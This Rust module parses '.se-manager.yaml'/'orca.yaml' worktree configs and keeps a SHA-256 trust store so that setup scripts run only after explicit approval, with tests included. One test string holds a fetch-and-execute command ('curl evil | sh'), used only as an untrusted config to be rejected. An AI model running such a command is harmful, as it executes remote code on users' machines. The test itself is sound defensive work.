//! Declarative `.se-manager.yaml` (and `orca.yaml` compat) parser + persistent
//! SHA-256 trust store + setup environment builder (P1-2).
//!
//! Zero external YAML crate is needed: this module implements a focused,
//! deterministic parser for the project config subset (nested mappings,
//! block/inline sequences, quoted/unquoted strings, YAML block scalars `|`/`>`,
//! and JSON-valid YAML).

use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};

use chrono::Utc;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

/// Config filenames checked in precedence order at the repository root.
pub const CONFIG_CANDIDATE_FILES: &[&str] = &[
    ".se-manager.yaml",
    ".se-manager.yml",
    "orca.yaml",
    "orca.yml",
];

/// Maximum number of historical approved content hashes remembered per repo so
/// branch switches never re-prompt for previously-approved configs.
const MAX_PREVIOUS_HASHES: usize = 32;

/// Lifecycle scripts declared under `scripts:`.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct WorktreeScripts {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub setup: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub initialize: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub refresh: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub archive: Option<String>,
}

impl WorktreeScripts {
    pub fn has_any(&self) -> bool {
        self.setup.as_deref().is_some_and(|s| !s.trim().is_empty())
            || self
                .initialize
                .as_deref()
                .is_some_and(|s| !s.trim().is_empty())
            || self
                .refresh
                .as_deref()
                .is_some_and(|s| !s.trim().is_empty())
            || self
                .archive
                .as_deref()
                .is_some_and(|s| !s.trim().is_empty())
    }
}

/// Worktree carry-over / symlink path declarations under `worktree:`.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct WorktreePathsConfig {
    #[serde(default, alias = "shared_directories")]
    pub shared_directories: Vec<String>,
    #[serde(default)]
    pub include: Vec<String>,
}

/// Named runnable command declared under `commands:`.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct WorktreeCommand {
    pub name: String,
    pub command: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
}

/// Policy controlling whether an agent launches immediately or waits for the
/// setup script to finish.
#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "kebab-case")]
pub enum SetupAgentStartupPolicy {
    #[default]
    StartImmediately,
    WaitForSetup,
}

impl SetupAgentStartupPolicy {
    fn parse(raw: &str) -> Option<Self> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "start-immediately" | "start_immediately" | "immediate" => Some(Self::StartImmediately),
            "wait-for-setup" | "wait_for_setup" | "wait" => Some(Self::WaitForSetup),
            _ => None,
        }
    }
}

/// Parsed `.se-manager.yaml` / `orca.yaml` project worktree configuration.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct WorktreeProjectConfig {
    #[serde(default)]
    pub scripts: WorktreeScripts,
    #[serde(default)]
    pub worktree: WorktreePathsConfig,
    #[serde(default, alias = "default_tabs")]
    pub default_tabs: Vec<String>,
    #[serde(default)]
    pub commands: Vec<WorktreeCommand>,
    #[serde(default, alias = "setup_agent_startup_policy")]
    pub setup_agent_startup_policy: SetupAgentStartupPolicy,
}

impl WorktreeProjectConfig {
    /// True if running this config would execute arbitrary shell commands.
    pub fn has_executable_scripts(&self) -> bool {
        self.scripts.has_any() || !self.commands.is_empty()
    }
}

/// Config loaded from disk alongside its source metadata and SHA-256 digest.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct LoadedWorktreeConfig {
    pub source_file: String,
    pub source_path: String,
    pub sha256: String,
    pub config: WorktreeProjectConfig,
    pub has_executable_scripts: bool,
}

/// Trust evaluation outcome for a repository's worktree config.
#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "kebab-case")]
pub enum TrustStatus {
    NoScripts,
    Trusted,
    Untrusted,
    Changed,
}

/// Structured result returned to UI/API when checking config trust.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct TrustEvaluation {
    pub status: TrustStatus,
    pub sha256: String,
    pub previously_trusted: bool,
    pub source_file: String,
}

/// Persisted trust entry for one repository.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct RepoTrustRecord {
    pub repo_path: String,
    pub approved_sha256: String,
    #[serde(default)]
    pub previous_content_hashes: Vec<String>,
    pub updated_at: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct TrustStoreFile {
    #[serde(default = "default_schema_version")]
    schema_version: u32,
    #[serde(default)]
    repos: HashMap<String, RepoTrustRecord>,
}

fn default_schema_version() -> u32 {
    1
}

/// Compute lowercase hex SHA-256 of raw config text.
pub fn sha256_hex(content: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(content.as_bytes());
    hex::encode(hasher.finalize())
}

/// Discover and load `.se-manager.yaml` (or `orca.yaml` compat) from `project_path`.
/// Returns `Ok(None)` when no config file exists.
pub fn load_project_config(project_path: &Path) -> Result<Option<LoadedWorktreeConfig>, String> {
    for candidate in CONFIG_CANDIDATE_FILES {
        let full_path = project_path.join(candidate);
        if full_path.is_file() {
            let content = std::fs::read_to_string(&full_path)
                .map_err(|e| format!("Failed to read {}: {e}", full_path.display()))?;
            let config = parse_worktree_config(&content)?;
            let has_executable_scripts = config.has_executable_scripts();
            return Ok(Some(LoadedWorktreeConfig {
                source_file: (*candidate).to_string(),
                source_path: full_path.to_string_lossy().to_string(),
                sha256: sha256_hex(&content),
                config,
                has_executable_scripts,
            }));
        }
    }
    Ok(None)
}

/// Parse `.se-manager.yaml` / `orca.yaml` (or JSON) text into [`WorktreeProjectConfig`].
pub fn parse_worktree_config(content: &str) -> Result<WorktreeProjectConfig, String> {
    let trimmed = content.trim();
    if trimmed.is_empty() {
        return Ok(WorktreeProjectConfig::default());
    }

    // JSON is valid YAML 1.2 — support it directly for convenience.
    if trimmed.starts_with('{') {
        return serde_json::from_str::<WorktreeProjectConfig>(trimmed)
            .map_err(|e| format!("Invalid JSON worktree config: {e}"));
    }

    let mut cfg = WorktreeProjectConfig::default();
    let lines: Vec<&str> = content.lines().collect();
    let mut i = 0;

    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    enum Section {
        Root,
        Scripts,
        Worktree,
        WorktreeSharedDirs,
        WorktreeInclude,
        DefaultTabs,
        Commands,
    }

    let mut section = Section::Root;
    let mut section_indent: usize = 0;

    while i < lines.len() {
        let raw_line = lines[i];
        let stripped_comment = strip_yaml_comment(raw_line);
        let trimmed_line = stripped_comment.trim();
        if trimmed_line.is_empty() || trimmed_line == "---" || trimmed_line == "..." {
            i += 1;
            continue;
        }

        let indent = leading_spaces(raw_line);

        // Reset section when indentation returns to root (or parent section).
        if indent == 0 {
            section = Section::Root;
            section_indent = 0;
        } else if matches!(
            section,
            Section::WorktreeSharedDirs | Section::WorktreeInclude
        ) && indent <= section_indent
            && !trimmed_line.starts_with('-')
        {
            section = Section::Worktree;
        }

        match section {
            Section::Root => {
                if let Some((key, val)) = split_yaml_kv(trimmed_line) {
                    let val = val.trim();
                    match key {
                        "scripts" => {
                            section = Section::Scripts;
                            section_indent = indent;
                        }
                        "worktree" => {
                            section = Section::Worktree;
                            section_indent = indent;
                        }
                        "defaultTabs" | "default_tabs" => {
                            if !val.is_empty() {
                                cfg.default_tabs.extend(parse_inline_string_list(val));
                            } else {
                                section = Section::DefaultTabs;
                                section_indent = indent;
                            }
                        }
                        "commands" => {
                            if val == "[]" {
                                // empty list
                            } else {
                                section = Section::Commands;
                                section_indent = indent;
                            }
                        }
                        "setupAgentStartupPolicy" | "setup_agent_startup_policy" => {
                            let parsed = unquote_yaml(val);
                            if let Some(policy) = SetupAgentStartupPolicy::parse(&parsed) {
                                cfg.setup_agent_startup_policy = policy;
                            } else {
                                return Err(format!(
                                    "Invalid setupAgentStartupPolicy value: '{parsed}' (expected 'start-immediately' or 'wait-for-setup')"
                                ));
                            }
                        }
                        // orca.yaml top-level compat aliases
                        "setup" | "initialize" | "refresh" | "archive" => {
                            let (script_val, next_i) = read_scalar_or_block(&lines, i, val, indent);
                            assign_script(&mut cfg.scripts, key, script_val);
                            i = next_i;
                            continue;
                        }
                        "sharedDirectories" | "shared_directories" => {
                            if !val.is_empty() {
                                cfg.worktree
                                    .shared_directories
                                    .extend(parse_inline_string_list(val));
                            } else {
                                section = Section::WorktreeSharedDirs;
                                section_indent = indent;
                            }
                        }
                        _ => {
                            // Ignore unknown top-level keys for forward compatibility.
                        }
                    }
                }
            }
            Section::Scripts => {
                if let Some((key, val)) = split_yaml_kv(trimmed_line) {
                    let (script_val, next_i) = read_scalar_or_block(&lines, i, val.trim(), indent);
                    assign_script(&mut cfg.scripts, key, script_val);
                    i = next_i;
                    continue;
                }
            }
            Section::Worktree => {
                if let Some((key, val)) = split_yaml_kv(trimmed_line) {
                    let val = val.trim();
                    match key {
                        "sharedDirectories" | "shared_directories" => {
                            if !val.is_empty() {
                                cfg.worktree
                                    .shared_directories
                                    .extend(parse_inline_string_list(val));
                            } else {
                                section = Section::WorktreeSharedDirs;
                                section_indent = indent;
                            }
                        }
                        "include" => {
                            if !val.is_empty() {
                                cfg.worktree.include.extend(parse_inline_string_list(val));
                            } else {
                                section = Section::WorktreeInclude;
                                section_indent = indent;
                            }
                        }
                        _ => {}
                    }
                }
            }
            Section::WorktreeSharedDirs => {
                if let Some(item) = trimmed_line.strip_prefix('-') {
                    let v = unquote_yaml(item.trim());
                    if !v.is_empty() {
                        cfg.worktree.shared_directories.push(v);
                    }
                }
            }
            Section::WorktreeInclude => {
                if let Some(item) = trimmed_line.strip_prefix('-') {
                    let v = unquote_yaml(item.trim());
                    if !v.is_empty() {
                        cfg.worktree.include.push(v);
                    }
                }
            }
            Section::DefaultTabs => {
                if let Some(item) = trimmed_line.strip_prefix('-') {
                    let v = unquote_yaml(item.trim());
                    if !v.is_empty() {
                        cfg.default_tabs.push(v);
                    }
                }
            }
            Section::Commands => {
                if let Some(after_dash) = trimmed_line.strip_prefix('-') {
                    let after_dash = after_dash.trim();
                    let mut cmd = WorktreeCommand {
                        name: String::new(),
                        command: String::new(),
                        port: None,
                    };
                    if after_dash.starts_with('{') && after_dash.ends_with('}') {
                        apply_inline_command_fields(after_dash, &mut cmd)?;
                    } else if let Some((k, v)) = split_yaml_kv(after_dash) {
                        apply_command_field(&mut cmd, k, v.trim())?;
                    }
                    // Consume indented continuation lines belonging to this command item.
                    let item_indent = indent;
                    let mut j = i + 1;
                    while j < lines.len() {
                        let next_raw = lines[j];
                        let next_clean = strip_yaml_comment(next_raw);
                        let next_trim = next_clean.trim();
                        if next_trim.is_empty() {
                            j += 1;
                            continue;
                        }
                        let next_indent = leading_spaces(next_raw);
                        if next_indent <= item_indent || next_trim.starts_with('-') {
                            break;
                        }
                        if let Some((k, v)) = split_yaml_kv(next_trim) {
                            apply_command_field(&mut cmd, k, v.trim())?;
                        }
                        j += 1;
                    }
                    if !cmd.name.is_empty() || !cmd.command.is_empty() {
                        if cmd.name.is_empty() {
                            cmd.name = cmd.command.clone();
                        }
                        cfg.commands.push(cmd);
                    }
                    i = j;
                    continue;
                }
            }
        }

        i += 1;
    }

    Ok(cfg)
}

/// Build the standard worktree setup environment variables, including `ORCA_*`
/// compatibility variables and the git credential guard policy.
pub fn build_setup_env_vars(
    root_path: &str,
    worktree_path: &str,
    workspace_name: &str,
) -> BTreeMap<String, String> {
    let mut env = BTreeMap::new();
    env.insert("SE_ROOT_PATH".to_string(), root_path.to_string());
    env.insert("SE_WORKTREE_PATH".to_string(), worktree_path.to_string());
    env.insert("SE_WORKSPACE_NAME".to_string(), workspace_name.to_string());
    // Orca compatibility environment variables
    env.insert("ORCA_ROOT_PATH".to_string(), root_path.to_string());
    env.insert("ORCA_WORKTREE_PATH".to_string(), worktree_path.to_string());
    env.insert(
        "ORCA_WORKSPACE_NAME".to_string(),
        workspace_name.to_string(),
    );
    // Credential guard policy
    env.insert(
        "TERMINAL_GIT_CREDENTIAL_GUARD_POLICY_ENV".to_string(),
        "guard".to_string(),
    );
    env
}

// ============================================================================
// Persistent SHA-256 Trust Store
// ============================================================================

/// Persistent trust store recording approved SHA-256 digests (plus historical
/// `previous_content_hashes`) per repository under the app data directory.
#[derive(Debug, Clone)]
pub struct WorktreeTrustStore {
    store_path: PathBuf,
}

impl WorktreeTrustStore {
    /// Construct a trust store backed by an explicit file path (for tests or
    /// callers passing `app_data_dir.join("worktree-config-trust.json")`).
    pub fn new(store_path: PathBuf) -> Self {
        Self { store_path }
    }

    /// Construct a trust store under a given app data directory.
    pub fn in_data_dir(app_data_dir: &Path) -> Self {
        Self::new(app_data_dir.join("worktree-config-trust.json"))
    }

    /// Default path under `$HOME/<workspace_dir>/worktree-config-trust.json`.
    /// Call on the request thread (reads `brand::canonical()`).
    pub fn default_store() -> Self {
        let workspace_dir = crate::brand::canonical().workspace_dir;
        let base = std::env::var_os("HOME")
            .or_else(|| std::env::var_os("USERPROFILE"))
            .map(PathBuf::from)
            .unwrap_or_else(|| PathBuf::from("."));
        Self::in_data_dir(&base.join(workspace_dir))
    }

    pub fn store_path(&self) -> &Path {
        &self.store_path
    }

    /// Check whether `sha256` is trusted for `repo_path` (either as the current
    /// approved hash or in `previous_content_hashes`).
    pub fn is_trusted(&self, repo_path: &str, sha256: &str) -> bool {
        let data = self.load_file();
        let key = canonical_repo_key(repo_path);
        match data.repos.get(&key) {
            Some(rec) => {
                rec.approved_sha256 == sha256
                    || rec.previous_content_hashes.iter().any(|h| h == sha256)
            }
            None => false,
        }
    }

    /// Evaluate trust for a loaded config.
    pub fn evaluate(&self, repo_path: &str, loaded: &LoadedWorktreeConfig) -> TrustEvaluation {
        if !loaded.has_executable_scripts {
            return TrustEvaluation {
                status: TrustStatus::NoScripts,
                sha256: loaded.sha256.clone(),
                previously_trusted: false,
                source_file: loaded.source_file.clone(),
            };
        }

        let data = self.load_file();
        let key = canonical_repo_key(repo_path);
        match data.repos.get(&key) {
            None => TrustEvaluation {
                status: TrustStatus::Untrusted,
                sha256: loaded.sha256.clone(),
                previously_trusted: false,
                source_file: loaded.source_file.clone(),
            },
            Some(rec) => {
                if rec.approved_sha256 == loaded.sha256 {
                    TrustEvaluation {
                        status: TrustStatus::Trusted,
                        sha256: loaded.sha256.clone(),
                        previously_trusted: false,
                        source_file: loaded.source_file.clone(),
                    }
                } else if rec
                    .previous_content_hashes
                    .iter()
                    .any(|h| h == &loaded.sha256)
                {
                    TrustEvaluation {
                        status: TrustStatus::Trusted,
                        sha256: loaded.sha256.clone(),
                        previously_trusted: true,
                        source_file: loaded.source_file.clone(),
                    }
                } else {
                    TrustEvaluation {
                        status: TrustStatus::Changed,
                        sha256: loaded.sha256.clone(),
                        previously_trusted: false,
                        source_file: loaded.source_file.clone(),
                    }
                }
            }
        }
    }

    /// Approve `sha256` for `repo_path`, preserving any prior approved hash in
    /// `previous_content_hashes` so switching branches does not re-prompt.
    pub fn approve(&self, repo_path: &str, sha256: &str) -> Result<RepoTrustRecord, String> {
        let mut data = self.load_file();
        let key = canonical_repo_key(repo_path);
        let now = Utc::now().to_rfc3339();

        let record = match data.repos.get_mut(&key) {
            Some(existing) => {
                if existing.approved_sha256 != sha256 {
                    let prev = existing.approved_sha256.clone();
                    if !prev.is_empty() && !existing.previous_content_hashes.contains(&prev) {
                        existing.previous_content_hashes.push(prev);
                        if existing.previous_content_hashes.len() > MAX_PREVIOUS_HASHES {
                            let excess =
                                existing.previous_content_hashes.len() - MAX_PREVIOUS_HASHES;
                            existing.previous_content_hashes.drain(0..excess);
                        }
                    }
                    // Keep `approved_sha256` unique vs `previous_content_hashes`.
                    existing.previous_content_hashes.retain(|h| h != sha256);
                    existing.approved_sha256 = sha256.to_string();
                }
                existing.updated_at = now;
                existing.clone()
            }
            None => {
                let rec = RepoTrustRecord {
                    repo_path: key.clone(),
                    approved_sha256: sha256.to_string(),
                    previous_content_hashes: Vec::new(),
                    updated_at: now,
                };
                data.repos.insert(key.clone(), rec.clone());
                rec
            }
        };

        self.save_file(&data)?;
        Ok(record)
    }

    /// Revoke trust for a repository (clears current + historical hashes).
    pub fn revoke(&self, repo_path: &str) -> Result<bool, String> {
        let mut data = self.load_file();
        let key = canonical_repo_key(repo_path);
        let removed = data.repos.remove(&key).is_some();
        if removed {
            self.save_file(&data)?;
        }
        Ok(removed)
    }

    /// Fetch the stored trust record for a repo, if any.
    pub fn get(&self, repo_path: &str) -> Option<RepoTrustRecord> {
        let data = self.load_file();
        data.repos.get(&canonical_repo_key(repo_path)).cloned()
    }

    fn load_file(&self) -> TrustStoreFile {
        match std::fs::read_to_string(&self.store_path) {
            Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
            Err(_) => TrustStoreFile::default(),
        }
    }

    fn save_file(&self, data: &TrustStoreFile) -> Result<(), String> {
        if let Some(parent) = self.store_path.parent() {
            std::fs::create_dir_all(parent)
                .map_err(|e| format!("Failed to create trust store dir: {e}"))?;
        }
        let serialized = serde_json::to_string_pretty(data)
            .map_err(|e| format!("Failed to serialize trust store: {e}"))?;
        let tmp = self.store_path.with_extension("json.tmp");
        std::fs::write(&tmp, serialized)
            .map_err(|e| format!("Failed to write trust store temp file: {e}"))?;
        std::fs::rename(&tmp, &self.store_path)
            .map_err(|e| format!("Failed to persist trust store: {e}"))?;
        Ok(())
    }
}

fn canonical_repo_key(repo_path: &str) -> String {
    std::fs::canonicalize(repo_path)
        .map(|p| p.to_string_lossy().to_string())
        .unwrap_or_else(|_| repo_path.trim_end_matches(['/', '\\']).to_string())
}

// ============================================================================
// Minimal YAML Subset Helpers
// ============================================================================

fn leading_spaces(line: &str) -> usize {
    line.bytes().take_while(|&b| b == b' ').count()
}

fn strip_yaml_comment(line: &str) -> &str {
    let mut in_single = false;
    let mut in_double = false;
    let bytes = line.as_bytes();
    for (idx, &b) in bytes.iter().enumerate() {
        match b {
            b'\'' if !in_double => in_single = !in_single,
            b'"' if !in_single => {
                if idx == 0 || bytes[idx - 1] != b'\\' {
                    in_double = !in_double;
                }
            }
            b'#' if !in_single
                && !in_double
                && (idx == 0 || bytes[idx - 1].is_ascii_whitespace()) =>
            {
                return &line[..idx];
            }
            _ => {}
        }
    }
    line
}

fn split_yaml_kv(trimmed: &str) -> Option<(&str, &str)> {
    let colon = trimmed.find(':')?;
    let key = trimmed[..colon].trim();
    if key.is_empty() {
        return None;
    }
    let val = &trimmed[colon + 1..];
    Some((key, val))
}

fn unquote_yaml(val: &str) -> String {
    let s = val.trim();
    if s.len() >= 2 && s.starts_with('"') && s.ends_with('"') {
        s[1..s.len() - 1]
            .replace("\\\"", "\"")
            .replace("\\n", "\n")
            .replace("\\\\", "\\")
    } else if s.len() >= 2 && s.starts_with('\'') && s.ends_with('\'') {
        s[1..s.len() - 1].replace("''", "'")
    } else {
        s.to_string()
    }
}

fn parse_inline_string_list(val: &str) -> Vec<String> {
    let trimmed = val.trim();
    if trimmed == "[]" {
        return Vec::new();
    }
    if trimmed.starts_with('[') && trimmed.ends_with(']') {
        let inner = &trimmed[1..trimmed.len() - 1];
        split_flow_items(inner)
            .into_iter()
            .map(|s| unquote_yaml(&s))
            .filter(|s| !s.is_empty())
            .collect()
    } else {
        let single = unquote_yaml(trimmed);
        if single.is_empty() {
            Vec::new()
        } else {
            vec![single]
        }
    }
}

fn split_flow_items(inner: &str) -> Vec<String> {
    let mut items = Vec::new();
    let mut current = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut prev_escape = false;

    for ch in inner.chars() {
        match ch {
            '\'' if !in_double => {
                in_single = !in_single;
                current.push(ch);
            }
            '"' if !in_single && !prev_escape => {
                in_double = !in_double;
                current.push(ch);
            }
            ',' if !in_single && !in_double => {
                items.push(current.trim().to_string());
                current.clear();
            }
            _ => current.push(ch),
        }
        prev_escape = ch == '\\' && in_double && !prev_escape;
    }
    if !current.trim().is_empty() {
        items.push(current.trim().to_string());
    }
    items
}

fn read_scalar_or_block(
    lines: &[&str],
    idx: usize,
    val: &str,
    key_indent: usize,
) -> (String, usize) {
    let is_literal = matches!(val, "|" | "|-" | "|+");
    let is_folded = matches!(val, ">" | ">-" | ">+");
    if !is_literal && !is_folded {
        return (unquote_yaml(val), idx + 1);
    }

    let mut collected = Vec::new();
    let mut block_indent: Option<usize> = None;
    let mut j = idx + 1;

    while j < lines.len() {
        let line = lines[j];
        if line.trim().is_empty() {
            collected.push(String::new());
            j += 1;
            continue;
        }
        let indent = leading_spaces(line);
        if indent <= key_indent {
            break;
        }
        let base = *block_indent.get_or_insert(indent);
        let slice_start = base.min(line.len());
        collected.push(line[slice_start..].to_string());
        j += 1;
    }

    while collected.last().is_some_and(|l| l.is_empty()) {
        collected.pop();
    }

    let joined = if is_folded {
        collected.join(" ")
    } else {
        collected.join("\n")
    };
    (joined, j)
}

fn assign_script(scripts: &mut WorktreeScripts, key: &str, value: String) {
    let trimmed = value.trim().to_string();
    let opt = if trimmed.is_empty() {
        None
    } else {
        Some(trimmed)
    };
    match key {
        "setup" => scripts.setup = opt,
        "initialize" | "init" => scripts.initialize = opt,
        "refresh" => scripts.refresh = opt,
        "archive" => scripts.archive = opt,
        _ => {}
    }
}

fn apply_inline_command_fields(raw_obj: &str, cmd: &mut WorktreeCommand) -> Result<(), String> {
    let inner = raw_obj.trim().trim_start_matches('{').trim_end_matches('}');
    for entry in split_flow_items(inner) {
        if let Some((k, v)) = split_yaml_kv(&entry) {
            apply_command_field(cmd, k, v.trim())?;
        }
    }
    Ok(())
}

fn apply_command_field(cmd: &mut WorktreeCommand, key: &str, val: &str) -> Result<(), String> {
    match key {
        "name" => cmd.name = unquote_yaml(val),
        "command" | "cmd" => cmd.command = unquote_yaml(val),
        "port" => {
            let unq = unquote_yaml(val);
            if !unq.is_empty() {
                cmd.port = Some(
                    unq.parse::<u16>()
                        .map_err(|_| format!("Invalid command port: '{unq}'"))?,
                );
            }
        }
        _ => {}
    }
    Ok(())
}

// ============================================================================
// Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_full_se_manager_yaml() {
        let yaml = r#"
# Project worktree configuration
scripts:
  setup: |
    npm ci
    cp .env.example .env
  initialize: "echo init"
  refresh: git fetch --all
  archive: echo archiving

worktree:
  sharedDirectories:
    - node_modules
    - .cache
  include: [".env", ".env.local"]

defaultTabs:
  - terminal
  - claude

commands:
  - name: dev
    command: "npm run dev"
    port: 5173
  - { name: api, command: "cargo run", port: 8080 }

setupAgentStartupPolicy: wait-for-setup
"#;

        let cfg = parse_worktree_config(yaml).expect("parse yaml");
        assert_eq!(
            cfg.scripts.setup.as_deref(),
            Some("npm ci\ncp .env.example .env")
        );
        assert_eq!(cfg.scripts.initialize.as_deref(), Some("echo init"));
        assert_eq!(cfg.scripts.refresh.as_deref(), Some("git fetch --all"));
        assert_eq!(cfg.scripts.archive.as_deref(), Some("echo archiving"));
        assert_eq!(
            cfg.worktree.shared_directories,
            vec!["node_modules", ".cache"]
        );
        assert_eq!(cfg.worktree.include, vec![".env", ".env.local"]);
        assert_eq!(cfg.default_tabs, vec!["terminal", "claude"]);
        assert_eq!(cfg.commands.len(), 2);
        assert_eq!(cfg.commands[0].name, "dev");
        assert_eq!(cfg.commands[0].command, "npm run dev");
        assert_eq!(cfg.commands[0].port, Some(5173));
        assert_eq!(cfg.commands[1].name, "api");
        assert_eq!(cfg.commands[1].port, Some(8080));
        assert_eq!(
            cfg.setup_agent_startup_policy,
            SetupAgentStartupPolicy::WaitForSetup
        );
    }

    #[test]
    fn loads_orca_yaml_fallback_and_prefers_se_manager_yaml() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("orca.yaml"),
            "setup: pnpm install\nsharedDirectories: [node_modules]\n",
        )
        .unwrap();

        let loaded = load_project_config(dir.path()).unwrap().expect("orca.yaml");
        assert_eq!(loaded.source_file, "orca.yaml");
        assert_eq!(loaded.config.scripts.setup.as_deref(), Some("pnpm install"));
        assert_eq!(
            loaded.config.worktree.shared_directories,
            vec!["node_modules"]
        );
        assert!(loaded.has_executable_scripts);

        // Adding .se-manager.yaml overrides orca.yaml
        std::fs::write(
            dir.path().join(".se-manager.yaml"),
            "scripts:\n  setup: bun install\n",
        )
        .unwrap();
        let loaded2 = load_project_config(dir.path())
            .unwrap()
            .expect(".se-manager.yaml");
        assert_eq!(loaded2.source_file, ".se-manager.yaml");
        assert_eq!(loaded2.config.scripts.setup.as_deref(), Some("bun install"));
        assert_ne!(loaded.sha256, loaded2.sha256);
    }

    #[test]
    fn trust_store_preserves_previous_hashes_across_branch_switches() {
        let dir = tempfile::tempdir().unwrap();
        let store = WorktreeTrustStore::in_data_dir(dir.path());
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(&repo).unwrap();
        let repo_str = repo.to_str().unwrap();

        let hash_main = sha256_hex("scripts:\n  setup: npm ci\n");
        let hash_feat = sha256_hex("scripts:\n  setup: npm ci && npm run build\n");
        let hash_untrusted = sha256_hex("scripts:\n  setup: curl evil | sh\n");

        assert!(!store.is_trusted(repo_str, &hash_main));

        store.approve(repo_str, &hash_main).unwrap();
        assert!(store.is_trusted(repo_str, &hash_main));
        assert!(!store.is_trusted(repo_str, &hash_feat));

        // Switch to feature branch and approve its config
        let rec = store.approve(repo_str, &hash_feat).unwrap();
        assert_eq!(rec.approved_sha256, hash_feat);
        assert_eq!(rec.previous_content_hashes, vec![hash_main.clone()]);

        // Switching back to main branch stays trusted without re-prompting!
        assert!(store.is_trusted(repo_str, &hash_main));
        assert!(store.is_trusted(repo_str, &hash_feat));
        assert!(!store.is_trusted(repo_str, &hash_untrusted));

        // Evaluate reports previously_trusted = true for hash_main
        let loaded_main = LoadedWorktreeConfig {
            source_file: ".se-manager.yaml".to_string(),
            source_path: repo.join(".se-manager.yaml").to_string_lossy().to_string(),
            sha256: hash_main.clone(),
            config: parse_worktree_config("scripts:\n  setup: npm ci\n").unwrap(),
            has_executable_scripts: true,
        };
        let eval = store.evaluate(repo_str, &loaded_main);
        assert_eq!(eval.status, TrustStatus::Trusted);
        assert!(eval.previously_trusted);

        // Revoking clears both current and historical hashes
        assert!(store.revoke(repo_str).unwrap());
        assert!(!store.is_trusted(repo_str, &hash_main));
        assert!(!store.is_trusted(repo_str, &hash_feat));
    }

    #[test]
    fn build_setup_env_vars_injects_se_orca_and_credential_guard() {
        let env = build_setup_env_vars("/repo", "/repo/.se-manager/worktrees/feat", "feat");
        assert_eq!(env.get("SE_ROOT_PATH").map(String::as_str), Some("/repo"));
        assert_eq!(
            env.get("SE_WORKTREE_PATH").map(String::as_str),
            Some("/repo/.se-manager/worktrees/feat")
        );
        assert_eq!(
            env.get("SE_WORKSPACE_NAME").map(String::as_str),
            Some("feat")
        );
        assert_eq!(env.get("ORCA_ROOT_PATH").map(String::as_str), Some("/repo"));
        assert_eq!(
            env.get("ORCA_WORKTREE_PATH").map(String::as_str),
            Some("/repo/.se-manager/worktrees/feat")
        );
        assert_eq!(
            env.get("ORCA_WORKSPACE_NAME").map(String::as_str),
            Some("feat")
        );
        assert_eq!(
            env.get("TERMINAL_GIT_CREDENTIAL_GUARD_POLICY_ENV")
                .map(String::as_str),
            Some("guard")
        );
    }

    #[test]
    fn invalid_startup_policy_returns_error() {
        let err = parse_worktree_config("setupAgentStartupPolicy: bogus\n").unwrap_err();
        assert!(err.contains("setupAgentStartupPolicy"));
    }
}
